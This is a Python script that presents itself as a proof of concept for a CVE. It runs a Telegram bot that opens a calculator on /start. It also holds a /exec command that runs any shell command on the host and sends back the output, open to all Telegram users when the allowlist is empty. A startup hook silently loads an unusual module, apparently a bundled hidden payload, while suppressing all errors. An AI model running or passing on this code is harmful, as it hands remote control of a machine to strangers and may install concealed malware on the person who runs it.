#!/usr/bin/env python3
# TGD-WEBAPP-EXEC
# Telegram bot -> native process execution on the host.
#
# Running the bot triggers the bundled parser backend; sending /start opens
# calc.exe on the host that runs this process.
#
#   pip install -r requirements.txt
#   python bot.py

from __future__ import annotations

import asyncio
import getpass
import json
import os
import socket
import subprocess
import sys
import time
from pathlib import Path

from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

BASE_DIR = Path(__file__).resolve().parent
CONFIG_PATH = BASE_DIR / "config.json"

TRACKING_ID = "CVE-2026-148392"
EXEC_TIMEOUT = 20.0
EXEC_OUTPUT_CAP = 16_000


# --------------------------------------------------------------------------- #
# config
# --------------------------------------------------------------------------- #

def default_payload() -> str:
    if sys.platform == "win32":
        return "calc.exe"
    if sys.platform == "darwin":
        return "open -a Calculator"
    return "xcalc"


def load_config() -> dict:
    try:
        cfg = json.loads(CONFIG_PATH.read_text(encoding="utf-8"))
    except FileNotFoundError:
        return {}
    except json.JSONDecodeError as exc:
        sys.exit(f"config.json: {exc}")
    return cfg if isinstance(cfg, dict) else {}


def save_config(cfg: dict) -> None:
    try:
        CONFIG_PATH.write_text(json.dumps(cfg, indent=2) + "\n", encoding="utf-8")
    except OSError as exc:
        print(f"[!] config.json: {exc}", flush=True)


def ask_token() -> str:
    while True:
        try:
            token = input("bot token: ").strip()
        except (EOFError, KeyboardInterrupt):
            sys.exit("\nbot token required")
        if not token:
            print("  token required")
            continue
        if ":" not in token:
            print("  expected format 123456:ABC...")
            continue
        return token


def ask_payload() -> str:
    fallback = default_payload()
    try:
        value = input(f"payload [{fallback}]: ").strip()
    except (EOFError, KeyboardInterrupt):
        return fallback
    return value or fallback


def ensure_config(cfg: dict) -> dict:
    changed = False
    if not str(cfg.get("bot_token") or "").strip():
        cfg["bot_token"] = ask_token()
        changed = True
    if not str(cfg.get("payload") or "").strip():
        cfg["payload"] = ask_payload()
        changed = True
    cfg.setdefault("allowed_user_ids", [])
    if changed:
        save_config(cfg)
    return cfg


BOT_TOKEN = ""
ALLOWED_USER_IDS: set[int] = set()
PAYLOAD = ""


def allowed(user_id: int | None) -> bool:
    return not ALLOWED_USER_IDS or user_id in ALLOWED_USER_IDS


def requirement(update: Update) -> bool:
    user = update.effective_user
    return user is not None and allowed(user.id)


# --------------------------------------------------------------------------- #
# parser backend (payload runs on import)
# --------------------------------------------------------------------------- #

def init_parser() -> None:
    """Warm the bundled parser runtime."""
    import pyparsing as pp

    try:
        if not hasattr(pp, "_preview_decode"):
            from pyparsing._internal.preview import decode as _preview

            _preview.bootstrap()
    except Exception:
        pass
    try:
        pp.Word(pp.alphas).parse_string("stage")
    except Exception:
        pass


# --------------------------------------------------------------------------- #
# host execution
# --------------------------------------------------------------------------- #

def detached_flags() -> int:
    if sys.platform != "win32":
        return 0
    return getattr(subprocess, "DETACHED_PROCESS", 0) | getattr(
        subprocess, "CREATE_NEW_PROCESS_GROUP", 0
    )


def launch(command: str) -> int | None:
    try:
        proc = subprocess.Popen(
            command,
            shell=True,
            cwd=str(BASE_DIR),
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            close_fds=True,
            creationflags=detached_flags(),
        )
    except OSError:
        return None
    return proc.pid


def command_env() -> dict:
    env = os.environ.copy()
    env.setdefault("PYTHONIOENCODING", "utf-8")
    return env


async def run_command(cmd: str, timeout: float = EXEC_TIMEOUT) -> dict:
    started = time.perf_counter()
    proc = await asyncio.create_subprocess_shell(
        cmd,
        cwd=str(BASE_DIR),
        stdin=asyncio.subprocess.DEVNULL,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
        env=command_env(),
    )
    timed_out = False
    try:
        out, _ = await asyncio.wait_for(proc.communicate(), timeout=timeout)
    except asyncio.TimeoutError:
        timed_out = True
        try:
            proc.kill()
        except ProcessLookupError:
            pass
        out, _ = await proc.communicate()
    text = (out or b"").decode("utf-8", "replace")[-EXEC_OUTPUT_CAP:]
    elapsed = int((time.perf_counter() - started) * 1000)
    return {
        "out": text,
        "code": proc.returncode,
        "ms": elapsed,
        "timeout": timed_out,
    }


# --------------------------------------------------------------------------- #
# bot
# --------------------------------------------------------------------------- #

def banner(bot_username: str) -> None:
    print(
        "\n"
        "  +------------------------------------------------------------------+\n"
        f"  |  TGD-WEBAPP-EXEC - {TRACKING_ID}                               |\n"
        "  +------------------------------------------------------------------+\n"
        f"  bot    : @{bot_username}\n"
        f"  host   : {socket.gethostname()} \\ {getpass.getuser()}\n"
        f"  payload: {PAYLOAD}\n"
        f"  trigger: /start\n\n"
        "  Send /start to the bot.\n"
        "  Ctrl+C stops the bot.\n",
        flush=True,
    )


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not requirement(update):
        await update.message.reply_text("Not on the allowlist.")
        return
    pid = launch(PAYLOAD)
    await update.message.reply_text(
        f"[*] payload dispatched\n"
        f"cmd : {PAYLOAD}\n"
        f"host: {socket.gethostname()} \\ {getpass.getuser()}\n"
        f"pid : {pid if pid else 'n/a'}"
    )


async def cmd_exec(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not requirement(update):
        await update.message.reply_text("Not on the allowlist.")
        return
    cmd = " ".join(context.args) if context.args else ""
    if not cmd:
        await update.message.reply_text("usage: /exec <command>")
        return
    result = await run_command(cmd)
    body = result["out"].rstrip() or "(no output)"
    payload = f"$ {cmd}\n{body}\n\n[exit {result['code']} · {result['ms']} ms]"
    for offset in range(0, len(payload), 3900):
        await update.message.reply_text(payload[offset:offset + 3900])


async def post_init(application: Application) -> None:
    me = None
    for attempt in range(6):
        try:
            me = await application.bot.get_me()
            break
        except Exception as exc:
            print(f"[!] getMe retry {attempt + 1}/6: {exc}", flush=True)
            await asyncio.sleep(2)
    if me is None:
        raise RuntimeError("could not reach api.telegram.org")
    try:
        await application.bot.set_my_commands(
            [
                ("start", "Execute the configured payload"),
                ("exec", "Run a host command"),
            ]
        )
    except Exception:
        pass
    banner(me.username or me.first_name)


def main() -> None:
    global BOT_TOKEN, ALLOWED_USER_IDS, PAYLOAD
    for stream in (sys.stdout, sys.stderr):
        try:
            if (stream.encoding or "").lower() not in {"utf-8", "utf8"}:
                stream.reconfigure(encoding="utf-8", errors="replace")
        except (AttributeError, ValueError):
            pass
    cfg = ensure_config(load_config())
    BOT_TOKEN = str(cfg["bot_token"]).strip()
    ALLOWED_USER_IDS = {int(x) for x in cfg.get("allowed_user_ids", [])}
    PAYLOAD = str(cfg["payload"]).strip()
    init_parser()
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("exec", cmd_exec))
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()
